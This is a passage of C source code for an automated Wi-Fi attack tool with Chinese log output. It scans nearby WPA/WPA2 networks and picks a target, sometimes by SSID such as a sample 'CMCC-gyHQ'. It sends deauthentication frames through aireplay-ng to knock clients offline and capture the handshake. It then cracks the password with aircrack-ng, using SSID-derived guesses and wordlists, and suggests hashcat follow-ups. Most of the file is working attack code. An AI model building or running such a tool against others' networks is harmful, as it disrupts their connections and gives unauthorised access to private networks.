        char *eq = strchr(line, '='); if (!eq) continue;
        *eq = 0;
        char *val = eq + 1;
        if (strcmp(line, "STATE_DICT_PATH") == 0) strncpy(dict, val, dsize - 1);
        else if (strcmp(line, "STATE_OFFSET") == 0) *offset = atol(val);
        else if (strcmp(line, "STATE_DONE") == 0) *done = atoi(val);
    }
    fclose(fp);
}

static int cmp_stage(const void *a, const void *b) {
    const Stage *sa = a, *sb = b;
    if (sa->lines < sb->lines) return -1;
    if (sa->lines > sb->lines) return 1;
    return 0;
}

static int crack_smart(const char *session_dir, const char *ssid,
                       const char *bssid, const char *cap,
                       const char *mykey_dir) {
    char pwpath[1024];
    snprintf(pwpath, sizeof(pwpath), "%s/cracked_password.txt", session_dir);
    if (file_nonempty(pwpath)) {
        char line[256] = "";
        FILE *fp = fopen(pwpath, "r");
        if (fp) { fgets(line, sizeof(line), fp); fclose(fp); }
        char *nl = strchr(line, '\n'); if (nl) *nl = 0;
        log_printf("[+] 该会话已破解，密码: %s\n", line);
        return 1;
    }

    char gen_dir[1024];
    snprintf(gen_dir, sizeof(gen_dir), "%s/gen_dict", session_dir);
    mkdir_p(gen_dir);
    char ssid_dict[1024];
    snprintf(ssid_dict, sizeof(ssid_dict), "%s/ssid_targeted.txt", gen_dir);

    log_printf("[*] 生成基于 SSID 的定向候选密码...\n");
    long ssid_count = generate_ssid_candidates(ssid, ssid_dict);
    if (ssid_count < 0) ssid_count = 0;
    log_printf("[+] 生成 %ld 个定向候选: %s\n", ssid_count, ssid_dict);

    Stage dict_stages[MAX_STAGES];
    int n_dict = 0;
    DIR *d = opendir(mykey_dir);
    if (d) {
        struct dirent *de;
        while ((de = readdir(d)) && n_dict < MAX_STAGES) {
            if (de->d_name[0] == '.') continue;
            size_t l = strlen(de->d_name);
            int ok = 0;
            if (l > 4 && strcmp(de->d_name + l - 4, ".txt") == 0) ok = 1;
            else if (l > 4 && strcmp(de->d_name + l - 4, ".lst") == 0) ok = 1;
            else if (l > 4 && strcmp(de->d_name + l - 4, ".dic") == 0) ok = 1;
            if (!ok) continue;
            char path[1024];
            snprintf(path, sizeof(path), "%s/%s", mykey_dir, de->d_name);
            struct stat st;
            if (stat(path, &st) != 0 || !S_ISREG(st.st_mode)) continue;
            strncpy(dict_stages[n_dict].name, de->d_name, sizeof(dict_stages[n_dict].name) - 1);
            strncpy(dict_stages[n_dict].path, path, sizeof(dict_stages[n_dict].path) - 1);
            dict_stages[n_dict].lines = count_lines(path);
            n_dict++;
        }
        closedir(d);
    }
    qsort(dict_stages, (size_t)n_dict, sizeof(Stage), cmp_stage);

    Stage stages[MAX_STAGES + 1];
    int total = 0;
    strncpy(stages[total].name, "SSID定向", sizeof(stages[total].name) - 1);
    strncpy(stages[total].path, ssid_dict, sizeof(stages[total].path) - 1);
    stages[total].lines = ssid_count;
    total++;
    for (int i = 0; i < n_dict && total < MAX_STAGES + 1; i++) stages[total++] = dict_stages[i];

    log_printf("\n[*] 破解阶段规划 (%d 个阶段):\n", total);
    for (int i = 0; i < total; i++) {
        log_printf("    阶段 %d: %-35s (%ld 条)\n", i + 1, stages[i].name, stages[i].lines);
    }

    char prog_dict[1024];
    long prog_offset = 0;
    int prog_done = 0;
    load_progress(session_dir, prog_dict, sizeof(prog_dict), &prog_offset, &prog_done);
    if (prog_done) {
        log_printf("[*] 该会话所有字典阶段之前已完成，未找到密码。\n");
        return 0;
    }
    if (prog_dict[0]) {
        log_printf("[*] 读取到破解进度: OFFSET=%ld DICT=%s\n", prog_offset, prog_dict);
    }

    int start_idx = 0;
    long first_offset = 0;
    int resuming = 0;
    if (prog_dict[0]) {
        for (int i = 0; i < total; i++) {
            if (strcmp(stages[i].path, prog_dict) == 0) {
                start_idx = i;
                first_offset = prog_offset;
                resuming = 1;
                break;
            }
        }
        if (!resuming) log_printf("[!] 上次进度字典不在当前阶段列表，从头开始。\n");
    }

    long chunk_lines = CHUNK_DEFAULT;
    const char *env_chunk = getenv("CRACK_CHUNK_LINES");
    if (env_chunk && atol(env_chunk) > 0) chunk_lines = atol(env_chunk);
    char chunk_path[1024];
    snprintf(chunk_path, sizeof(chunk_path), "%s/_chunk.txt", session_dir);

    for (int idx = start_idx; idx < total; idx++) {
        const char *dict = stages[idx].path;
        long total_lines = stages[idx].lines;
        long offset = (idx == start_idx && resuming) ? first_offset : 0;

        if (total_lines <= 0) {
            log_printf("[*] 阶段 %d/%d: %s 为空，跳过\n", idx + 1, total, stages[idx].name);
            continue;
        }
        if (offset >= total_lines) {
            log_printf("[*] 阶段 %d/%d: 已到末尾，跳过\n", idx + 1, total, stages[idx].name);
            if (idx < total - 1) save_progress(session_dir, stages[idx + 1].path, 0, 0);
            else save_progress(session_dir, "", 0, 1);
            continue;
        }

        log_printf("\n=========================================\n");
        log_printf("[阶段 %d/%d] %s (总 %ld 行，从第 %ld 行继续)\n",
                   idx + 1, total, stages[idx].name, total_lines, offset + 1);
        log_printf("=========================================\n");

        FILE *fp = fopen(dict, "r");
        if (!fp) {
            log_printf("[!] 无法打开字典: %s\n", dict);
            continue;
        }
        char *line = NULL;
        size_t lcap = 0;
        for (long i = 0; i < offset; i++) {
            if (getline(&line, &lcap, fp) < 0) break;
        }

        while (1) {
            if (g_interrupted) {
                save_progress(session_dir, dict, offset, 0);
                unlink(chunk_path);
                free(line);
                fclose(fp);
                return -2;
            }
            FILE *chunk = fopen(chunk_path, "w");
            if (!chunk) {
                free(line);
                fclose(fp);
                return 0;
            }
            long take = 0;
            while (take < chunk_lines) {
                ssize_t n = getline(&line, &lcap, fp);
                if (n < 0) break;
                fputs(line, chunk);
                take++;
            }
            fclose(chunk);
            if (take == 0) break;

            save_progress(session_dir, dict, offset, 0);
            log_printf("\n[*] %s: 尝试行 %ld ~ %ld / %ld\n",
                       stages[idx].name, offset + 1, offset + take, total_lines);

            char found_key[256] = "";
            int r = run_aircrack(chunk_path, bssid, cap, found_key, sizeof(found_key));
            if (r == 1) {
                log_printf("\n  ========================================\n");
                log_printf("  [+] 密码找到: %s\n", found_key);
                log_printf("  ========================================\n");
                FILE *pw = fopen(pwpath, "w");
                if (pw) { fprintf(pw, "%s\n", found_key); fclose(pw); }
                save_progress(session_dir, "", 0, 1);
                unlink(chunk_path);
                free(line);
                fclose(fp);
                return 1;
            }
            if (r == -1 || g_interrupted) {
                unlink(chunk_path);
                free(line);
                fclose(fp);
                return -2;
            }
            offset += take;
            save_progress(session_dir, dict, offset, 0);
            unlink(chunk_path);
            log_printf("[*] 本块未命中，已保存进度: offset=%ld\n", offset);
        }
        free(line);
        fclose(fp);

        if (idx < total - 1) save_progress(session_dir, stages[idx + 1].path, 0, 0);
        else save_progress(session_dir, "", 0, 1);
    }
    log_printf("\n[!] 所有 %d 个阶段均未找到密码。\n", total);
    return 0;
}

static void print_usage(const char *prog) {
    printf("用法:\n");
    printf("  sudo %s [监听接口] [扫描时长(秒)]\n", prog);
    printf("  sudo %s [监听接口] [SSID] [短扫描时长(秒)]\n", prog);
    printf("示例:\n");
    printf("  sudo %s wlan1\n", prog);
    printf("  sudo %s wlan1 30\n", prog);
    printf("  sudo %s wlan1 CMCC-gyHQ 15\n", prog);
}

int main(int argc, char **argv) {
    signal(SIGINT, sig_handler);
    signal(SIGTERM, sig_handler);

    if (argc >= 2 && strcmp(argv[1], "--help") == 0) {
        print_usage(argv[0]);
        return 0;
    }
    if (geteuid() != 0) {
        fprintf(stderr, "[!] 请使用 sudo 运行此程序。\n");
        return 1;
    }

    const char *iface = (argc > 1) ? argv[1] : "wlan1";
    char target_ssid[128] = "";
    int scan_time = 30;
    if (argc > 2) {
        if (is_number(argv[2])) scan_time = atoi(argv[2]);
        else {
            strncpy(target_ssid, argv[2], sizeof(target_ssid) - 1);
            scan_time = (argc > 3) ? atoi(argv[3]) : 15;
        }
    }

    mkdir_p("wps_pp");
    mkdir_p("wps_pp/mykey");
    mkdir_p("wps_pp/sessions");
    cleanup_unsaved();

    char *iw_out = NULL;
    char *iw_argv[] = {"iw", "dev", (char *)iface, "info", NULL};
    run_cmd_capture(iw_argv, &iw_out, 0);
    int mon = (iw_out && strstr(iw_out, "type monitor")) ? 1 : 0;
    free(iw_out);
    if (!mon) {
        printf("[!] %s 不在 monitor 模式。请先切换：\n", iface);
        printf("    sudo ip link set %s down\n", iface);
        printf("    sudo iw dev %s set type monitor\n", iface);
        printf("    sudo ip link set %s up\n", iface);
        return 1;
    }
    printf("[*] 使用接口: %s\n", iface);

    get_own_macs(iface);
    printf("[*] 本机非监听接口 MAC（Deauth 时将跳过）:");
    if (n_own_macs == 0) printf(" 无");
    for (int i = 0; i < n_own_macs; i++) printf(" %s", own_macs[i]);
    printf("\n");

    char resume_dir[512] = "";
    if (target_ssid[0] == 0) {
        int r = choose_resume_session(resume_dir, sizeof(resume_dir));
        if (r < 0) return 0;
    } else {
        char found[512];
        if (find_saved_session_for_ssid(target_ssid, found, sizeof(found))) {
            printf("[*] 发现已保存会话匹配 SSID '%s': %s\n", target_ssid, found);
            printf("是否恢复该会话并继续？[Y/n]: ");
            fflush(stdout);
            char ans[32];
            if (fgets(ans, sizeof(ans), stdin) && (ans[0] == 'n' || ans[0] == 'N')) {
                /* new scan */
            } else {
                strncpy(resume_dir, found, sizeof(resume_dir) - 1);
            }
        }
    }

    char session_dir[1024] = "";
    char best_ssid[128] = "";
    char best_bssid[18] = "";
    int best_channel = 0;
    int best_power = 0;
    int clients = 0;
    int probes = 0;
    char cap_file[1024] = "";
    int captured = 0;

    if (resume_dir[0]) {
        strncpy(session_dir, resume_dir, sizeof(session_dir) - 1);
        Meta m;
        load_meta(session_dir, &m);
        strncpy(best_ssid, m.ssid, sizeof(best_ssid) - 1);
        strncpy(best_bssid, m.bssid, sizeof(best_bssid) - 1);
        best_channel = m.channel;

        open_log(session_dir);
        log_printf("==========================================\n");
        log_printf("  恢复已保存会话\n");
        log_printf("  时间: %s\n", ctime(&(time_t){time(NULL)}));
        log_printf("  ESSID: %s\n  BSSID: %s\n  信道: %d\n  会话目录: %s\n",
                   best_ssid, best_bssid, best_channel, session_dir);
        log_printf("==========================================\n");

        char pwpath[1024];
        snprintf(pwpath, sizeof(pwpath), "%s/cracked_password.txt", session_dir);
        if (file_nonempty(pwpath)) {
            char line[256] = "";
            FILE *fp = fopen(pwpath, "r");
            if (fp) { fgets(line, sizeof(line), fp); fclose(fp); }
            char *nl = strchr(line, '\n'); if (nl) *nl = 0;
            log_printf("[+] 该会话已破解，密码: %s\n", line);
            if (g_log) fclose(g_log);
            return 0;
        }

        if (find_handshake_cap(session_dir, best_bssid, cap_file, sizeof(cap_file))) {
            captured = 1;
            log_printf("[+] 会话中已有有效握手: %s\n", cap_file);
        } else {
            captured = 0;
            cap_file[0] = 0;
        }
    } else {
        char ts[32];
        get_timestamp(ts, sizeof(ts));
        char scan_prefix[1024];
        snprintf(scan_prefix, sizeof(scan_prefix), "wps_pp/sessions/_scan_%s", ts);

        printf("[*] 扫描附近网络 (%ds，仅 2.4GHz)...\n", scan_time);
        pid_t sp = start_airodump(iface, scan_prefix, NULL, 0, 1);
        sleep((unsigned)scan_time);
        stop_process(sp);

        char csv[1024];
        snprintf(csv, sizeof(csv), "%s-01.csv", scan_prefix);
        ApList list;
        if (parse_scan_csv(csv, &list) < 0) {
            printf("[!] 扫描未生成 CSV 文件: %s\n", csv);
            return 1;
        }

        printf("\n[*] 附近的 WPA/WPA2 网络：\n");
        printf("------------------------------------------------------------\n");
        printf("%-4s %-18s %-5s %-5s %-8s %-6s %s\n", "序号", "BSSID", "信道", "信号", "已关联", "Probe", "ESSID");
        printf("------------------------------------------------------------\n");
        for (int i = 0; i < list.n; i++) {
            AP *ap = &list.aps[i];
            printf("%-4d %-18s %-5d %-5d %-8d %-6d %s\n",
                   i + 1, ap->bssid, ap->channel, ap->power, ap->clients, ap->probes, ap->essid);
        }
        printf("------------------------------------------------------------\n");
        if (list.n == 0) {
            printf("[!] 未找到可用的 WPA/WPA2 网络。\n");
            return 1;
        }
        printf("[诊断] Station 记录=%d，已关联=%d，未关联/探测=%d\n",
               list.station_total, list.station_with_bssid, list.station_not_assoc);

        int sel = -1;
        if (target_ssid[0]) {
            int best_score = -1;
            int best_pwr = -9999;
            for (int pass = 0; pass < 2 && sel < 0; pass++) {
                for (int i = 0; i < list.n; i++) {
                    AP *ap = &list.aps[i];
                    int match = (pass == 0) ? (strcmp(ap->essid, target_ssid) == 0)
                                            : (strstr(ap->essid, target_ssid) != NULL);
                    if (!match) continue;
                    int score = ap->clients + ap->probes;
                    if (score > best_score || (score == best_score && ap->power > best_pwr)) {
                        best_score = score;
                        best_pwr = ap->power;
                        sel = i;
                    }
                }
            }
            if (sel < 0) {
                printf("[!] 未找到 SSID '%s'。\n", target_ssid);
                return 1;
            }
        } else {
            while (1) {
                printf("请输入目标序号或 ESSID: ");
                fflush(stdout);
                char buf[256];
                if (!fgets(buf, sizeof(buf), stdin)) return 1;
                char *nl = strchr(buf, '\n'); if (nl) *nl = 0;
                if (!buf[0]) continue;
                if (is_number(buf)) {
                    int idx = atoi(buf);
                    if (idx >= 1 && idx <= list.n) { sel = idx - 1; break; }
                }
                for (int i = 0; i < list.n; i++) {
                    if (strcmp(list.aps[i].essid, buf) == 0) { sel = i; break; }
                }
                if (sel < 0) {
                    for (int i = 0; i < list.n; i++) {
                        if (strstr(list.aps[i].essid, buf)) { sel = i; break; }
                    }
                }
                if (sel >= 0) break;
                printf("[!] 无效选择，请重试。\n");
            }
        }

        AP *ap = &list.aps[sel];
        strncpy(best_ssid, ap->essid, sizeof(best_ssid) - 1);
        strncpy(best_bssid, ap->bssid, sizeof(best_bssid) - 1);
        best_channel = ap->channel;
        best_power = ap->power;
        clients = ap->clients;
        probes = ap->probes;

        reset_target_clients();
        for (int j = 0; j < ap->n_client_macs; j++) add_target_client(ap->client_macs[j]);

        make_session_dir(best_ssid, best_bssid, ts, session_dir, sizeof(session_dir));
        mkdir_p(session_dir);

        char ap_copy[1024];
        snprintf(ap_copy, sizeof(ap_copy), "%s/ap_list.csv", session_dir);
        copy_file(csv, ap_copy);

        printf("是否为 SSID '%s' 保存处理信息并支持断点续解？[y/N]: ", best_ssid);
        fflush(stdout);
        char ans[32];
        if (fgets(ans, sizeof(ans), stdin) && (ans[0] == 'y' || ans[0] == 'Y')) {
            char keep[1024];
            snprintf(keep, sizeof(keep), "%s/.keep", session_dir);
            FILE *kf = fopen(keep, "w");
            if (kf) fclose(kf);
            printf("[+] 已标记保存会话: %s\n", session_dir);
        } else {
            printf("[*] 未保存。下次运行启动时会自动清理本会话目录和日志。\n");
        }

        save_meta(session_dir, best_ssid, best_bssid, best_channel, "");
        open_log(session_dir);

        log_printf("==========================================\n");
        log_printf("  新会话\n");
        log_printf("  时间: %s\n", ctime(&(time_t){time(NULL)}));
        log_printf("  ESSID: %s\n  BSSID: %s\n  信道: %d\n  信号: %d\n",
                   best_ssid, best_bssid, best_channel, best_power);
        log_printf("  已关联客户端: %d  Probe: %d\n", clients, probes);
        log_printf("  会话目录: %s\n", session_dir);
        log_printf("==========================================\n");
        log_printf("[+] 已选择: ESSID='%s' BSSID=%s 信道=%d 信号=%d 已关联=%d Probe=%d\n",
                   best_ssid, best_bssid, best_channel, best_power, clients, probes);
    }

    if (!captured) {
        char ts2[32];
        get_timestamp(ts2, sizeof(ts2));
        char re_prefix[1024];
        snprintf(re_prefix, sizeof(re_prefix), "%s/rescan_%s", session_dir, ts2);

        log_printf("\n[*] 锁定信道 %d 定向扫描 20s（不跳频，稳定获取客户端）...\n", best_channel);
        pid_t rp = start_airodump(iface, re_prefix, best_bssid, best_channel, 1);
        sleep(20);
        stop_process(rp);

        char re_csv[1024];
        snprintf(re_csv, sizeof(re_csv), "%s-01.csv", re_prefix);
        ApList rlist;
        if (parse_scan_csv(re_csv, &rlist) == 0) {
            AP *rap = find_ap(&rlist, best_bssid);
            if (rap) {
                log_printf("[+] 定向扫描结果: 已关联=%d Probe=%d\n", rap->clients, rap->probes);
                for (int j = 0; j < rap->n_client_macs; j++) add_target_client(rap->client_macs[j]);
                if (rap->clients + rap->probes > clients + probes) {
                    clients = rap->clients;
                    probes = rap->probes;
                }
            }
        }

        if (clients + probes == 0) {
            log_printf("[!] 警告: 定向扫描后仍未检测到客户端。\n");
        }

        char chbuf[16];
        snprintf(chbuf, sizeof(chbuf), "%d", best_channel);
        char *iwset[] = {"iw", "dev", (char *)iface, "set", "channel", chbuf, NULL};
        run_cmd_silent(iwset);

        char bs[32];
        bssid_safe(best_bssid, bs, sizeof(bs));
        char cap_prefix[1024];
        snprintf(cap_prefix, sizeof(cap_prefix), "%s/capture_%s_%s", session_dir, bs, ts2);

        log_printf("[*] 锁定信道 %d，开始抓包...\n", best_channel);
        pid_t cp = start_airodump(iface, cap_prefix, best_bssid, best_channel, 0);
        sleep(5);

        char cap_path[1024];
        snprintf(cap_path, sizeof(cap_path), "%s-01.cap", cap_prefix);

        for (int attempt = 1; attempt <= 5 && !captured; attempt++) {
            if (g_interrupted) break;
            log_printf("\n[*] 尝试 %d/5：发送定向 Deauth...\n", attempt);

            int n_ext = 0;
            char ext[MAX_TARGET_CLIENTS][18];
            for (int i = 0; i < n_target_clients; i++) {
                if (is_own_mac(target_clients[i])) {
                    log_printf("[!] 跳过本机接口 MAC %s\n", target_clients[i]);
                    continue;
                }
                strncpy(ext[n_ext], target_clients[i], 17);
                ext[n_ext][17] = 0;
                n_ext++;
            }

            if (n_ext > 0) {
                for (int i = 0; i < n_ext; i++) {
                    log_printf("[*] -> Deauth 定向客户端 %s\n", ext[i]);
                    char *args[] = {"aireplay-ng", "-D", "--deauth", "5",
                                    "-a", best_bssid, "-c", ext[i], (char *)iface, NULL};
                    run_cmd_silent(args);
                    sleep(1);
                }
            } else {
                log_printf("[!] 无可用的外部客户端 MAC，发送广播 Deauth（可能被客户端忽略）\n");
                char *args[] = {"aireplay-ng", "-D", "--deauth", "5",
                                "-a", best_bssid, (char *)iface, NULL};
                run_cmd_silent(args);
            }

            for (int sub = 1; sub <= 4; sub++) {
                sleep(3);
                if (g_interrupted) break;
                if (has_handshake(best_bssid, cap_path)) {
                    log_printf("[+] 握手捕获成功！\n");
                    captured = 1;
                    break;
                }
            }
        }
        stop_process(cp);

        if (access(cap_path, F_OK) == 0) {
            strncpy(cap_file, cap_path, sizeof(cap_file) - 1);
        }
        save_meta(session_dir, best_ssid, best_bssid, best_channel, cap_file);
    } else {
        log_printf("[*] 已有有效握手，跳过扫描抓包，直接进入破解/续解。\n");
    }

    if (g_interrupted) {
        log_printf("\n[!] 用户中断。已保存的信息保留在会话目录: %s\n", session_dir);
        if (g_log) fclose(g_log);
        return 130;
    }

    log_printf("\n==========================================\n");
    if (captured && cap_file[0] && access(cap_file, F_OK) == 0) {
        log_printf("  握手捕获成功 / 使用已有握手\n");
        log_printf("==========================================\n");
        log_printf("目标 ESSID : %s\n目标 BSSID : %s\n信道       : %d\n", best_ssid, best_bssid, best_channel);
        log_printf("已关联客户端: %d  Probe: %d\n捕获文件   : %s\n会话目录   : %s\n\n",
                   clients, probes, cap_file, session_dir);

        int r = crack_smart(session_dir, best_ssid, best_bssid, cap_file, "wps_pp/mykey");
        if (r == 1) {
            log_printf("\n[+] 破解完成，密码见上方。\n");
            log_printf("[*] 密码文件: %s/cracked_password.txt\n", session_dir);
        } else if (r == -2) {
            log_printf("\n[!] 破解被中断，进度已保存，可下次恢复。\n");
        } else {
            log_printf("\n[!] 智能破解未成功。后续建议：\n");
            log_printf("  1. 把更多字典放入 wps_pp/mykey/ 后恢复：\n");
            log_printf("     sudo ./auto_handshake %s '%s'\n", iface, best_ssid);
            log_printf("  2. 传到性能更强的电脑，用 hashcat + GPU：\n");
            log_printf("     hcxpcapngtool -o hash.hc22000 %s\n", cap_file);
            log_printf("     hashcat -m 22000 hash.hc22000 rockyou.txt\n");
        }
    } else {
        log_printf("  未能捕获有效握手\n");
        log_printf("==========================================\n");
        log_printf("捕获文件（可能不完整）: %s\n", cap_file[0] ? cap_file : "无");
        log_printf("已关联客户端: %d  Probe: %d\n", clients, probes);
        log_printf("会话目录: %s\n", session_dir);
        log_printf("建议:\n");
        log_printf("  - 确认外部客户端在线且活跃（手机/电脑产生流量）\n");
        log_printf("  - 手动定向测试：\n");
        log_printf("    sudo aireplay-ng -D --deauth 10 -a %s -c <客户端MAC> %s\n", best_bssid, iface);
        log_printf("  - 若目标启用了 PMF/WPA3，Deauth 可能无效\n");
    }

    log_printf("\n[*] 下次继续/恢复：\n");
    log_printf("    sudo ./auto_handshake %s '%s'\n", iface, best_ssid);
    log_printf("\n[*] 离线破解示例（需将字典放到 wps_pp/mykey/）：\n");
    log_printf("    aircrack-ng -w wps_pp/mykey/rockyou.txt %s\n", cap_file[0] ? cap_file : "<捕获文件>");
    log_printf("\n[*] 如需恢复 %s 为 managed 模式：\n", iface);
    log_printf("    sudo ip link set %s down\n", iface);
    log_printf("    sudo iw dev %s set type managed\n", iface);
    log_printf("    sudo ip link set %s up\n", iface);

    if (g_log) fclose(g_log);
    return 0;
}
